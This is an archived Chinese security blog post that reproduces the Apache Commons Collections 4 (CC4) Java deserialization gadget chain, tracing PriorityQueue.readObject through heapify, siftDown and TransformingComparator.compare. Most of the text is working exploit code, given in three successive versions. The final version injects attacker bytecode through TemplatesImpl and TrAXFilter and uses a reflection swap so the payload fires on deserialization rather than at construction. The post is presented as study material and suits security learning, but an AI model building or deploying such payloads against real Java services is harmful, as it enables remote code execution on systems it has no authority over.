---
title: Java反序列化CC4链
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/unnamed-2hsnwr.html
published_at: '2025-09-17'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Java安全
summary: 未命名环境准备之前三条链都是基于cc3的版本，后来又更新了一个cc4，TransformingComparator​莫名其妙多了一个可以被序列化的接口，所以这条链子就是利用这个来打的，让我们来学习复现一下 在pom.xml里添加
  12345<dependency> <groupId>org.apache.commons...
license: 版权归原作者所有
content_hash: sha256:7b818bbc8ceb59e488175ef7383baf6fbdab3bd674928e6df4fdc90b23e50fc9
---

> **原文标题**：Java反序列化CC4链
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/unnamed-2hsnwr.html>
> **发布日期**：2025-09-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 未命名

# 环境准备

之前三条链都是基于cc3的版本，后来又更新了一个cc4，`TransformingComparator`​莫名其妙多了一个可以被序列化的接口，所以这条链子就是利用这个来打的，让我们来学习复现一下

在pom.xml里添加

```xml
<dependency>
    <groupId>org.apache.commons</groupId>
    <artifactId>commons-collections4</artifactId>
    <version>4.0</version>
</dependency>
```

![image](./images/01.webp)

之后不要忘记点开maven文件如果是.class文件，点击Download Source

# 链子分析

注意一下import

​`import org.apache.commons.collections4.functors.*;`​

这个链子其实也是在CC1的基础上做了变化，只不过变化的是中间部分

## TransformingComparator

先进入`ChainedTransformer`​，找到`transform`​ Find Usages一下

最后是找到了这里

![image](./images/02.webp)

之所以是这里首先`TransformingComparator`​是可以被序列化的，然后还调用了transform，调用transform的方法还是一个比较常用的方法compare

![image](./images/03.webp)

接下来就往回找是哪个调用了`compare`​，继续向上find usages

## PriorityQueue

![image](./images/04.webp)

至于说是怎么找到这个的，还是那个思路，找`readObject`​里面某种方法调用了`compare`​

这需要java的基础知识，得对开发比较熟悉，因为这样直接find usages很多

ok，我们继续说PriorityQueue，找到里面的`readObject`​

![image](./images/05.webp)

其调用了heapify方法,

![image](./images/06.webp)

heapify有调用了siftDown方法,

![image](./images/07.webp)

其中的`siftDownUsingComparator`​中`comparator`​调用了compare方法

![image](./images/08.webp)

链子正好就拼接起来了

![image](./images/09.webp)

## EXP的书写

前面还是和CC3的一样

```java
package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.functors.*;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;

public class CC4Test {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();
        Class tc = templates.getClass();
        Field nameFiled = tc.getDeclaredField("_name");
        nameFiled.setAccessible(true);
        nameFiled.set(templates,"aaaa");
        Field bytecodes = tc.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);

        byte[] evil = Files.readAllBytes(Paths.get("D://tmp/class/Test.class"));
        byte[][] codes = {evil};
        bytecodes.set(templates,codes);

        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates});
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),  // 构造 setValue 的可控参数
                instantiateTransformer
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer<>(transformers);

    }
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

先看一下`TransformingComparator`​的构造函数，

![image](./images/10.webp)

可以直接传transformer

再看一下`PriorityQueue`​构造函数能不能把comparator直接传进去

![image](./images/11.webp)

也是可以直接传的

那么我们的exp就是

```java
package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.*;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.PriorityQueue;

public class CC4Test {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();
        Class tc = templates.getClass();
        Field nameFiled = tc.getDeclaredField("_name");
        nameFiled.setAccessible(true);
        nameFiled.set(templates,"aaaa");
        Field bytecodes = tc.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);

        byte[] evil = Files.readAllBytes(Paths.get("D://tmp/class/Test.class"));
        byte[][] codes = {evil};
        bytecodes.set(templates,codes);

        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates});
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),  // 构造 setValue 的可控参数
                instantiateTransformer
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer<>(transformers);

        TransformingComparator transformingComparator = new TransformingComparator<>(chainedTransformer);

        PriorityQueue priorityQueue = new PriorityQueue<>(transformingComparator);

        serialize(priorityQueue);
        unserialize("ser.bin");
    }
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

运行完发现并没有执行也没有报错，我们跟进去下个断点调试一下

![image](./images/12.webp)

之后继续往下走

![image](./images/13.webp)

这里的逻辑是size无符号右移一位，相当于 `size / 2`​，目前size为0，所以没有走到siftDown

至少size为2才可以进来

所以改一下我们的exp，加上

```java
priorityQueue.add(1);
priorityQueue.add(2);
```

出现报错

原因是add->offer->siftUp->siftUpUsingComparator里面调用了compare

所以本来想反序列化执行，但是本地直接执行了

我们可以把transformers或chainedTransformer先开始赋值一个没用的东西，然后add之后序列化再改过来

最终版本EXP

```java
package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.*;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.PriorityQueue;

public class CC4Test {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();
        Class tc = templates.getClass();
        Field nameFiled = tc.getDeclaredField("_name");
        nameFiled.setAccessible(true);
        nameFiled.set(templates,"aaaa");
        Field bytecodes = tc.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);

        byte[] evil = Files.readAllBytes(Paths.get("D://tmp/class/Test.class"));
        byte[][] codes = {evil};
        bytecodes.set(templates,codes);

        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates});
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),  // 构造 setValue 的可控参数
                instantiateTransformer
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer<>(transformers);

        TransformingComparator transformingComparator = new TransformingComparator<>(new ConstantTransformer<>(1));

        PriorityQueue priorityQueue = new PriorityQueue<>(transformingComparator);

        priorityQueue.add(1);
        priorityQueue.add(2);

        Class c = transformingComparator.getClass();
        Field transformerField = c.getDeclaredField("transformer");
        transformerField.setAccessible(true);
        transformerField.set(transformingComparator,chainedTransformer);

        serialize(priorityQueue);
        unserialize("ser.bin");
    }
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

![image](./images/14.webp)

‍
